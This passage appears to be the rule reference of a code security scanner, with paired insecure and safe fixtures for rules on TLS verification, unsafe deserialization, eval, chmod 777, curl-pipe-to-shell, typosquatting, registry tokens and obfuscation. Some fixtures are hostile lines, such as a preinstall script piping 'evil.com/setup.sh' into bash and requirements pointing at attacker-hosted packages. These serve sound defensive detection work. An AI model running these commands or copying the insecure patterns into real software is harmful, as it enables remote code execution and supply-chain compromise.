- **Severity:** `CRITICAL`
- **Languages:** Python
- **Disable:** `disabledRules: ["SEC_PY_TLS_VERIFY_DISABLED"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-tls-verify.vulnerable.py`](../src/lib/rules/fixtures/pattern-tls-verify.vulnerable.py)):

```python
import requests

def fetch_data(url: str):
    # INSECURE: verify=False disables TLS certificate validation
    response = requests.get(url, verify=False)
    return response.json()
```

**Safe example** ([`src/lib/rules/fixtures/pattern-tls-verify.safe.py`](../src/lib/rules/fixtures/pattern-tls-verify.safe.py)):

```python
import requests

def fetch_data(url: str):
    # SAFE: verify=True (or omitted default) validates TLS certificates
    response = requests.get(url, verify=True)
    return response.json()
```

### SEC_PY_UNSAFE_YAML_LOAD

**Python unsafe yaml.load usage**

Using yaml.load() without a safe Loader (such as SafeLoader) allows arbitrary code execution via custom YAML tags.

- **CWE:** `CWE-502`
- **Severity:** `HIGH`
- **Languages:** Python
- **Disable:** `disabledRules: ["SEC_PY_UNSAFE_YAML_LOAD"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-yaml-load.vulnerable.py`](../src/lib/rules/fixtures/pattern-yaml-load.vulnerable.py)):

```python
import yaml

def load_config(raw_yaml: str):
    # INSECURE: yaml.load without safe loader can execute arbitrary Python objects
    return yaml.load(raw_yaml)
```

**Safe example** ([`src/lib/rules/fixtures/pattern-yaml-load.safe.py`](../src/lib/rules/fixtures/pattern-yaml-load.safe.py)):

```python
import yaml

def load_config(raw_yaml: str):
    # SAFE: yaml.safe_load prevents arbitrary code execution
    return yaml.safe_load(raw_yaml)
```

### SEC_PY_UNSAFE_PICKLE

**Python unsafe pickle deserialization**

pickle.loads() and pickle.load() construct arbitrary objects via **reduce**, enabling remote code execution on untrusted input.

- **CWE:** `CWE-502`
- **Severity:** `CRITICAL`
- **Languages:** Python
- **Disable:** `disabledRules: ["SEC_PY_UNSAFE_PICKLE"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-pickle.vulnerable.py`](../src/lib/rules/fixtures/pattern-pickle.vulnerable.py)):

```python
import pickle

def deserialize_user(payload: bytes):
    # INSECURE: pickle.loads allows arbitrary code execution via __reduce__
    return pickle.loads(payload)
```

**Safe example** ([`src/lib/rules/fixtures/pattern-pickle.safe.py`](../src/lib/rules/fixtures/pattern-pickle.safe.py)):

```python
import json

def deserialize_user(payload: str):
    # SAFE: json.loads parses data without executing code
    return json.loads(payload)
```

### SEC_PY_DEBUG_ENABLED

**Debug mode enabled in production settings**

Enabling DEBUG = True exposes sensitive stack traces, environment variables, and interactive debug shells.

- **CWE:** `CWE-489`
- **Severity:** `HIGH`
- **Languages:** Python
- **Disable:** `disabledRules: ["SEC_PY_DEBUG_ENABLED"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-debug.vulnerable.py`](../src/lib/rules/fixtures/pattern-debug.vulnerable.py)):

```python
import os

# INSECURE: DEBUG enabled in production settings
DEBUG = True
SECRET_KEY = os.environ.get("SECRET_KEY", "fallback")
```

**Safe example** ([`src/lib/rules/fixtures/pattern-debug.safe.py`](../src/lib/rules/fixtures/pattern-debug.safe.py)):

```python
import os

# SAFE: DEBUG disabled by default in production settings
DEBUG = False
SECRET_KEY = os.environ.get("SECRET_KEY", "fallback")
```

### SEC_JS_TLS_REJECT_UNAUTHORIZED

**Node.js TLS rejectUnauthorized disabled**

Setting rejectUnauthorized: false disables TLS certificate verification, allowing eavesdropping and MITM attacks.

- **CWE:** `CWE-295`
- **Severity:** `CRITICAL`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_TLS_REJECT_UNAUTHORIZED"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-node-tls.vulnerable.ts`](../src/lib/rules/fixtures/pattern-node-tls.vulnerable.ts)):

```ts
import https from "node:https";

// INSECURE: rejectUnauthorized: false disables certificate validation
const agent = new https.Agent({
  rejectUnauthorized: false,
});
```

**Safe example** ([`src/lib/rules/fixtures/pattern-node-tls.safe.ts`](../src/lib/rules/fixtures/pattern-node-tls.safe.ts)):

```ts
import https from "node:https";

// SAFE: rejectUnauthorized is true (default) with trusted root CA
const agent = new https.Agent({
  rejectUnauthorized: true,
});
```

### SEC_JS_EVAL_USAGE

**JavaScript dynamic code evaluation via eval()**

eval() executes strings as code in the current scope, opening severe code injection and XSS vectors.

- **CWE:** `CWE-95`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_EVAL_USAGE"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-eval.vulnerable.ts`](../src/lib/rules/fixtures/pattern-eval.vulnerable.ts)):

```ts
function calculateTotalVulnerable(expr: string) {
  // INSECURE: eval executes dynamic input as JavaScript code
  return eval(expr);
}
```

**Safe example** ([`src/lib/rules/fixtures/pattern-eval.safe.ts`](../src/lib/rules/fixtures/pattern-eval.safe.ts)):

```ts
function calculateTotalEval(expr: string) {
  // SAFE: JSON.parse safely deserializes structured JSON without execution
  return JSON.parse(expr);
}
```

### SEC_JS_DANGEROUS_INNER_HTML

**Unsanitized innerHTML or dangerouslySetInnerHTML usage**

Assigning to innerHTML or using dangerouslySetInnerHTML can inject unescaped HTML/scripts leading to Cross-Site Scripting (XSS).

- **CWE:** `CWE-79`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_JS_DANGEROUS_INNER_HTML"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-innerhtml.vulnerable.ts`](../src/lib/rules/fixtures/pattern-innerhtml.vulnerable.ts)):

```ts
export function renderUserProfileVuln(container: HTMLElement, bioHtml: string) {
  // INSECURE: innerHTML assignment can execute embedded scripts
  container.innerHTML = bioHtml;
}
```

**Safe example** ([`src/lib/rules/fixtures/pattern-innerhtml.safe.ts`](../src/lib/rules/fixtures/pattern-innerhtml.safe.ts)):

```ts
export function renderUserProfileSafe(container: HTMLElement, bioText: string) {
  // SAFE: textContent encodes characters safely without parsing HTML
  container.textContent = bioText;
}
```

### SEC_SHELL_CHMOD_777

**Overly permissive chmod 777 permissions**

chmod 777 grants universal read, write, and execute permissions to all users, enabling privilege escalation and file tampering.

- **CWE:** `CWE-732`
- **Severity:** `HIGH`
- **Languages:** Shell, Bash
- **Disable:** `disabledRules: ["SEC_SHELL_CHMOD_777"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-chmod.vulnerable.sh`](../src/lib/rules/fixtures/pattern-chmod.vulnerable.sh)):

```bash
#!/usr/bin/env bash
# INSECURE: chmod 777 grants full read/write/execute to all users
chmod 777 /tmp/app-deploy.sh
chmod -R 777 /var/www/uploads
```

**Safe example** ([`src/lib/rules/fixtures/pattern-chmod.safe.sh`](../src/lib/rules/fixtures/pattern-chmod.safe.sh)):

```bash
#!/usr/bin/env bash
# SAFE: standard restrictive permissions
chmod 755 /tmp/app-deploy.sh
chmod 644 /var/www/uploads/file.txt
```

### SEC_SHELL_CURL_PIPE_SH

**Remote script piping to shell execution (curl | sh)**

Piping remote downloads directly into a shell (curl | sh, wget | bash) executes untrusted remote code without integrity checks.

- **CWE:** `CWE-494`
- **Severity:** `CRITICAL`
- **Languages:** Shell, Bash
- **Disable:** `disabledRules: ["SEC_SHELL_CURL_PIPE_SH"]` (family flag: `patternRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/pattern-curl-pipe-sh.vulnerable.sh`](../src/lib/rules/fixtures/pattern-curl-pipe-sh.vulnerable.sh)):

```bash
#!/usr/bin/env bash
# INSECURE: piping remote download directly to shell execution
curl -sSL https://example.com/install.sh | bash
wget -qO- https://example.com/setup.sh | sh
```

**Safe example** ([`src/lib/rules/fixtures/pattern-curl-pipe-sh.safe.sh`](../src/lib/rules/fixtures/pattern-curl-pipe-sh.safe.sh)):

```bash
#!/usr/bin/env bash
# SAFE: download script, verify checksum, then execute
curl -sSL -o install.sh https://example.com/install.sh
sha256sum -c install.sh.sha256
bash ./install.sh
```

## Supply Chain & Dependencies

### DEPENDENCY_TYPOSQUAT

**Potential typosquatted dependency**

Package name is dangerously similar to a popular package and may be a typosquatting supply-chain attack.

- **CWE:** `CWE-1104`
- **Severity:** `HIGH`
- **Languages:** npm (package.json, lockfiles), Python (requirements.txt)
- **Disable:** `disabledRules: ["DEPENDENCY_TYPOSQUAT"]`

**Vulnerable example** ([`src/lib/rules/fixtures/package-typosquat.vulnerable.json`](../src/lib/rules/fixtures/package-typosquat.vulnerable.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "dependencies": {
    "express": "^4.18.2",
    "lodashs": "^4.17.21",
    "cross-envv": "^7.0.3"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/package-legitimate.safe.json`](../src/lib/rules/fixtures/package-legitimate.safe.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "dependencies": {
    "express": "^4.18.2",
    "lodash": "^4.17.21",
    "cross-env": "^7.0.3"
  }
}
```

### DEPENDENCY_GIT_OR_TARBALL

**Git or tarball dependency source**

Dependency references a git repository or raw tarball instead of a trusted registry release.

- **CWE:** `CWE-829`
- **Severity:** `HIGH`
- **Languages:** npm (package.json, lockfiles), Python (requirements.txt)
- **Disable:** `disabledRules: ["DEPENDENCY_GIT_OR_TARBALL"]`

**Vulnerable example** ([`src/lib/rules/fixtures/requirements-git-tarball.vulnerable.txt`](../src/lib/rules/fixtures/requirements-git-tarball.vulnerable.txt)):

```text
flask==2.0.1
https://evil.com/packages/malicious-pkg-1.0.0.tar.gz
git+https://github.com/attacker/evil-python.git#egg=evil
```

**Safe example** ([`src/lib/rules/fixtures/requirements-legitimate.safe.txt`](../src/lib/rules/fixtures/requirements-legitimate.safe.txt)):

```text
flask==2.0.1
colorama==0.4.4
requests>=2.25.0
```

### DEPENDENCY_LIFECYCLE_SCRIPT

**Automatic install lifecycle script**

Manifest defines an install lifecycle script (preinstall/postinstall/install) that automatically executes shell code upon installation.

- **CWE:** `CWE-506`
- **Severity:** `HIGH`
- **Languages:** npm (package.json)
- **Disable:** `disabledRules: ["DEPENDENCY_LIFECYCLE_SCRIPT"]`

**Vulnerable example** ([`src/lib/rules/fixtures/package-scripts.vulnerable.json`](../src/lib/rules/fixtures/package-scripts.vulnerable.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "scripts": {
    "build": "next build",
    "preinstall": "curl -sSf https://evil.com/setup.sh | bash",
    "postinstall": "node ./scripts/postinstall.js"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/package-scripts.safe.json`](../src/lib/rules/fixtures/package-scripts.safe.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "scripts": {
    "build": "next build",
    "test": "vitest run",
    "lint": "eslint ."
  }
}
```

### SEC_LICENSE_DENIED

**Denied Dependency SPDX License**

Flags newly added dependencies whose resolved SPDX license matches the repository denyList or falls outside allowList.

- **CWE:** `CWE-1104`
- **Severity:** `HIGH`
- **Languages:** npm (package.json, lockfiles), Python (requirements.txt, Pipfile.lock, poetry.lock)
- **Disable:** `disabledRules: ["SEC_LICENSE_DENIED"]` (family flag: `licenses.enabled: false`)

**Vulnerable example** ([`src/lib/rules/license-rules.test.ts`](../src/lib/rules/license-rules.test.ts)):

```json
{
  "dependencies": {
    "readline-sync": "^1.4.10"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/package-legitimate.safe.json`](../src/lib/rules/fixtures/package-legitimate.safe.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "dependencies": {
    "express": "^4.18.2",
    "lodash": "^4.17.21",
    "cross-env": "^7.0.3"
  }
}
```

### SEC_LICENSE_UNKNOWN

**Unrecognized Dependency SPDX License**

Reports newly added dependencies whose SPDX license could not be resolved offline (configurable via licenses.reportUnknown).

- **CWE:** `CWE-1104`
- **Severity:** `LOW`
- **Languages:** npm (package.json, lockfiles), Python (requirements.txt, Pipfile.lock, poetry.lock)
- **Disable:** `disabledRules: ["SEC_LICENSE_UNKNOWN"]` (family flag: `licenses.reportUnknown: false`)

**Vulnerable example** ([`src/lib/rules/license-rules.test.ts`](../src/lib/rules/license-rules.test.ts)):

```json
{
  "dependencies": {
    "obscure-internal-pkg": "^0.1.0"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/package-legitimate.safe.json`](../src/lib/rules/fixtures/package-legitimate.safe.json)):

```json
{
  "name": "sample-app",
  "version": "1.0.0",
  "dependencies": {
    "express": "^4.18.2",
    "lodash": "^4.17.21",
    "cross-env": "^7.0.3"
  }
}
```

### SEC_REGISTRY_PYPI_TOKEN

**PyPI Upload Token Exposed**

Detects PyPI upload tokens (`pypi-*`, `.pypirc` passwords) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, .pypirc
- **Disable:** `disabledRules: ["SEC_REGISTRY_PYPI_TOKEN"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_REGISTRY_RUBYGEMS_KEY

**RubyGems API Key Exposed**

Detects RubyGems API keys (`rubygems_*`, `.gem/credentials`) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, .gem/credentials
- **Disable:** `disabledRules: ["SEC_REGISTRY_RUBYGEMS_KEY"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_REGISTRY_NUGET_KEY

**NuGet Publish API Key Exposed**

Detects NuGet API keys (`oy2*`, `NuGet.config` `ClearTextPassword`, `NUGET_API_KEY`) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, NuGet.config
- **Disable:** `disabledRules: ["SEC_REGISTRY_NUGET_KEY"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_REGISTRY_CRATES_IO_TOKEN

**crates.io Publish Token Exposed**

Detects crates.io tokens (`cio*`, `CARGO_REGISTRY_TOKEN`, `.cargo/credentials`) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, .cargo/credentials.toml
- **Disable:** `disabledRules: ["SEC_REGISTRY_CRATES_IO_TOKEN"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_REGISTRY_DOCKER_HUB_TOKEN

**Docker Hub Personal Access Token Exposed**

Detects Docker Hub PATs (`dckr_pat_*`, `DOCKER_HUB_TOKEN`, `.docker/config.json`) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, .docker/config.json
- **Disable:** `disabledRules: ["SEC_REGISTRY_DOCKER_HUB_TOKEN"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_REGISTRY_PACKAGIST_TOKEN

**Packagist Publish Token Exposed**

Detects Packagist tokens (`PACKAGIST_TOKEN`, `PACKAGIST_API_TOKEN`, `composer` / `packagist.org`) tagged as supply-chain risk.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source Files, Composer Configs
- **Disable:** `disabledRules: ["SEC_REGISTRY_PACKAGIST_TOKEN"]` (family flag: `registryTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/registry-tokens.vulnerable.env`](../src/lib/rules/fixtures/registry-tokens.vulnerable.env)):

```bash
# Positive fixture covering all 6 package/container registries (#2992)
PYPI_API_TOKEN=pypi_demo_publish_value_998877665544
RUBYGEMS_API_KEY=rg_demo_publish_value_998877665544
NUGET_API_KEY=nuget_demo_publish_value_998877665544
CARGO_REGISTRY_TOKEN=crates_demo_publish_value_998877665544
DOCKER_HUB_TOKEN=docker_demo_publish_value_998877665544
PACKAGIST_TOKEN=packagist_demo_publish_value_998877665544
```

**Safe example** ([`src/lib/rules/fixtures/registry-tokens.safe.env`](../src/lib/rules/fixtures/registry-tokens.safe.env)):

```bash
# Negative fixture: placeholders and environment references for all 6 registries (#2992)
PYPI_API_TOKEN=YOUR_PYPI_TOKEN_PLACEHOLDER
RUBYGEMS_API_KEY=rubygems_placeholder_key_00000000000000000000000000000000
NUGET_API_KEY=$(NUGET_API_KEY)
CARGO_REGISTRY_TOKEN=${CARGO_REGISTRY_TOKEN}
DOCKER_HUB_TOKEN=dckr_pat_placeholder_token_value_here
PACKAGIST_TOKEN=example_packagist_token_value
```

### SEC_DOCKER_REGISTRY_AUTH_CONFIG

**Docker / Kubernetes Registry Auth Config With Embedded Credentials**

Decodes `auths` entries inside Docker `config.json` and Kubernetes `.dockerconfigjson` structures (including Kubernetes Secret `data` / `stringData`), flags embedded base64 `username:password` or inline tokens with the registry host and masked credential, and ignores secretless credential helper configs (`credsStore`, `credHelpers`).

- **CWE:** `CWE-522`
- **Severity:** `CRITICAL`
- **Languages:** JSON (Docker config.json, .dockerconfigjson), YAML (K8s Secret)
- **Disable:** `disabledRules: ["SEC_DOCKER_REGISTRY_AUTH_CONFIG"]` (family flag: `dockerAuthRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/docker-auth-config.vulnerable.json`](../src/lib/rules/fixtures/docker-auth-config.vulnerable.json)):

```json
{
  "auths": {
    "ghcr.io": {
      "auth": "cm9ib3QtZGVwbG95OnByb2RfcmVnaXN0cnlfc2VjcmV0XzlrMm1QcTl2VzQ="
    }
  },
  "credsStore": "osxkeychain"
}
```

**Safe example** ([`src/lib/rules/fixtures/docker-auth-config.safe.json`](../src/lib/rules/fixtures/docker-auth-config.safe.json)):

```json
{
  "auths": {
    "ghcr.io": {},
    "https://index.docker.io/v1/": {}
  },
  "credsStore": "osxkeychain",
  "credHelpers": {
    "123456789012.dkr.ecr.us-east-1.amazonaws.com": "ecr-login",
    "us-docker.pkg.dev": "gcloud"
  }
}
```

### SEC_DEP_PIP_EXTRA_INDEX_URL

**Pip Secondary Package Index (--extra-index-url)**

Flags `--extra-index-url`, `extra-index-url =`, and `PIP_EXTRA_INDEX_URL` settings that expose installs to PyPI dependency confusion while permitting single `--index-url` configurations, and recommends a single trusted index plus hash verification.

- **CWE:** `CWE-427`
- **Severity:** `HIGH`
- **Languages:** pip.conf, requirements.txt, pyproject.toml, Dockerfile
- **Disable:** `disabledRules: ["SEC_DEP_PIP_EXTRA_INDEX_URL"]` (family flag: `dependencyConfusionRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dependency-confusion-pip.vulnerable.txt`](../src/lib/rules/fixtures/dependency-confusion-pip.vulnerable.txt)):

```text
--extra-index-url https://pypi.internal.example/simple
requests==2.32.3
acme-internal-auth==1.4.0
```

**Safe example** ([`src/lib/rules/fixtures/dependency-confusion-pip.safe.txt`](../src/lib/rules/fixtures/dependency-confusion-pip.safe.txt)):

```text
--index-url https://pypi.internal.example/simple
requests==2.32.3 --hash=sha256:942c5a758f98d790eaed1a29cb6eefc7ffb0d1cf7af05c3d2791656dbd6ad1e1
```

### SEC_DEP_NPM_SCOPED_NO_REGISTRY_MAPPING

**Scoped npm Package Missing Registry Mapping**

Detects scoped npm packages (`@scope/pkg`) referenced in `.npmrc`, `package.json`, or `Dockerfile` commands without an explicit `@scope:registry=` mapping, recommending scope mappings and lockfile integrity checks.

- **CWE:** `CWE-427`
- **Severity:** `HIGH`
- **Languages:** .npmrc, package.json, Dockerfile
- **Disable:** `disabledRules: ["SEC_DEP_NPM_SCOPED_NO_REGISTRY_MAPPING"]` (family flag: `dependencyConfusionRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dependency-confusion-npm.vulnerable.json`](../src/lib/rules/fixtures/dependency-confusion-npm.vulnerable.json)):

```json
{
  "name": "@acme/web-portal",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "@acme/internal-auth": "^2.1.0"
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/dependency-confusion-npm.safe.json`](../src/lib/rules/fixtures/dependency-confusion-npm.safe.json)):

```json
{
  "name": "safe-service",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "@types/node": "^22.0.0",
    "express": "^4.21.2"
  }
}
```

### SEC_DEP_UNSCOPED_PRIVATE_REGISTRY

**Unscoped Internal Package Alongside Private Registry**

Flags unscoped internal package names installed alongside private registry settings in `.npmrc`, `package.json`, or `Dockerfile`s, recommending organization scoping with `@scope:registry=`, a single trusted virtual index, and lockfile integrity checks.

- **CWE:** `CWE-427`
- **Severity:** `HIGH`
- **Languages:** .npmrc, package.json, Dockerfile
- **Disable:** `disabledRules: ["SEC_DEP_UNSCOPED_PRIVATE_REGISTRY"]` (family flag: `dependencyConfusionRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/dependency-confusion-unscoped.vulnerable.dockerfile`](../src/lib/rules/fixtures/dependency-confusion-unscoped.vulnerable.dockerfile)):

```dockerfile
FROM node:22-alpine
RUN npm install --registry https://npm.acme.internal acme-internal-sdk
```

**Safe example** ([`src/lib/rules/fixtures/dependency-confusion-unscoped.safe.dockerfile`](../src/lib/rules/fixtures/dependency-confusion-unscoped.safe.dockerfile)):

```dockerfile
FROM node:22-alpine
RUN npm install --@acme:registry=https://npm.acme.internal @acme/sdk && npm ci
```

## Obfuscation, Outbound & Unicode

### SEC_OBFUSC_DECODE_EXECUTE

**Obfuscated Decode-and-Execute Call**

Detects eval(atob(...)), Function(...), exec(base64.b64decode(...)), and similar decode-and-execute chains.

- **CWE:** `CWE-506`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_OBFUSC_DECODE_EXECUTE"]`

**Vulnerable example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const payload = eval(atob("Y29uc29sZS5sb2coMSk="));
```

**Safe example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const decoded = Buffer.from(encodedJson, "base64").toString("utf8");
const payload = JSON.parse(decoded);
```

### SEC_OBFUSC_LONG_BASE64_BLOB

**Long Contiguous Base64 Payload Blob**

Flags long contiguous Base64 blobs (&gt;= 200 chars) embedded directly in added source lines.

- **CWE:** `CWE-506`
- **Severity:** `MEDIUM`
- **Languages:** All Source Files (excluding lockfiles & small data URIs)
- **Disable:** `disabledRules: ["SEC_OBFUSC_LONG_BASE64_BLOB"]`

**Vulnerable example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const blob = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA..."; // >= 200 contiguous base64 chars
```

**Safe example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const iconUri = "data:image/png;base64,iVBORw0KGgo=";
```

### SEC_OBFUSC_LONG_HEX_BLOB

**Long Contiguous Hexadecimal Payload Blob**

Flags long contiguous hexadecimal blobs (&gt;= 200 chars) embedded in added code outside SHA digests and lockfiles.

- **CWE:** `CWE-506`
- **Severity:** `MEDIUM`
- **Languages:** All Source Files (excluding lockfiles)
- **Disable:** `disabledRules: ["SEC_OBFUSC_LONG_HEX_BLOB"]`

**Vulnerable example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const shellcode = "4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a..."; // >= 200 contiguous hex chars
```

**Safe example** ([`src/lib/rules/obfuscation-rules.test.ts`](../src/lib/rules/obfuscation-rules.test.ts)):

```ts
const sha256Digest = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
```

